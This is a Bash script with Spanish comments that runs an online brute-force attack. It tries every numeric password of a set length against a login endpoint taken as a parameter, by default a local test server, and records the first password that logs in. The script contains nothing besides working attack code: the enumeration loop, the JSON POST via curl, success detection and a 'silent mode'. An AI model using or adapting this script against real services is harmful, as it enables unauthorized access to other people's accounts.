#!/bin/bash
set -u

URL="${1:-http://127.0.0.1:8000/login}"
USER="${2:-str}"  # Usuario por defecto: "str"
PASSWORD_LENGTH="${3:-2}"  # Longitud de la contraseña numérica (default: 2 dígitos para "12") - MODIFICADO
LOGFILE="attack_log.txt"
MAX_POSSIBLE=$((10**PASSWORD_LENGTH))  # Total posible: solo para info, no limita
PROGRESS_INTERVAL=500  # Log de progreso cada N intentos (ajusta o setea a un número alto para menos output)

# Validación básica: longitud debe ser >0
if [[ $PASSWORD_LENGTH -le 0 || $PASSWORD_LENGTH -gt 6 ]]; then  # Límite alto para evitar rangos enormes
    echo "Error: Longitud debe ser 1-6 dígitos. Usando default 2." >&2
    PASSWORD_LENGTH=2
    MAX_POSSIBLE=100
fi

echo "=== Ataque de Fuerza Bruta Generativo (Silencioso, Sin Límites) ===" > "$LOGFILE"
echo "Objetivo: $URL" | tee -a "$LOGFILE"
echo "Usuario objetivo: $USER" | tee -a "$LOGFILE"
echo "Longitud de contraseñas: $PASSWORD_LENGTH dígitos numéricos (00... a 99...)" | tee -a "$LOGFILE"
echo "Total combinaciones posibles: $MAX_POSSIBLE" | tee -a "$LOGFILE"
echo "Se detendrá solo al encontrar o agotar el rango. Modo silencioso activado." | tee -a "$LOGFILE"
echo "Inicio: $(date --iso-8601=seconds)" | tee -a "$LOGFILE"

attempts=0
start_time=$(date +%s)
found_pw=""
successful_login=false

# Función para generar y probar contraseñas numéricas de longitud fija (sin impresiones por intento)
generate_and_try() {
    local length=$1
    local max_num=$((10**length - 1))
    # Bucle para generar TODOS los números de 0 a max_num, sin límites
    for i in $(seq 0 $max_num); do
        pw=$(printf "%0${length}d" $i)  # Formato: e.g., "01" para i=1, "12" para i=12
        ((attempts++))
        
        # Progreso mínimo: solo cada INTERVAL intentos (silencioso)
        if [[ $((attempts % PROGRESS_INTERVAL)) -eq 0 ]]; then
            echo "Progreso: $attempts/$MAX_POSSIBLE intentos completados..." | tee -a "$LOGFILE"
        fi
        
        # Generar JSON de forma segura
        json_data=$(printf '{"name":"%s","password":"%s"}' "$USER" "$pw")
        
        response=$(curl -s -S -m 5 -X POST "$URL" \
            -H "Content-Type: application/json" \
            -d "$json_data" 2>/dev/null) || {
            # Silencioso en errores: solo continúa sin loggear cada fallo
            continue
        }

        # Verificar respuesta exacta en JSON (sin imprimir response)
        if echo "$response" | grep -q '"resp":"login exitoso"'; then
            found_pw="$pw"
            elapsed=$(( $(date +%s) - start_time ))
            echo ">>> ¡CONTRASEÑA ENCONTRADA! $found_pw (intentos=$attempts, tiempo=${elapsed}s)" | tee -a "$LOGFILE"
            successful_login=true
            return 0  # Salir inmediatamente del bucle al encontrar
        fi

        # Pausa mínima para estabilidad (setea a 0 para máximo velocidad)
        sleep 0.1
    done
    return 1  # Agotó el rango sin encontrar
}

# Ejecutar el generador (correrá hasta encontrar o terminar, en silencio)
generate_and_try "$PASSWORD_LENGTH"

total_time=$(( $(date +%s) - start_time ))
if [[ "$successful_login" == true ]]; then
    echo "¡Resultado: Login exitoso con contraseña: $found_pw!" | tee -a "$LOGFILE"
else
    echo "Resultado: Contraseña no encontrada tras agotar el rango completo (intentos totales=$attempts)" | tee -a "$LOGFILE"
fi

echo "Tiempo total: ${total_time}s" | tee -a "$LOGFILE"
echo "Fin: $(date --iso-8601=seconds)" | tee -a "$LOGFILE"
echo "Log completo guardado en: $LOGFILE"

# Resumen final en pantalla (mínimo)
if [[ "$successful_login" == true ]]; then
    echo "¡Éxito! Contraseña encontrada: $found_pw (ver log para detalles)"
else
    echo "Rango agotado sin éxito. Ver log en $LOGFILE"
fi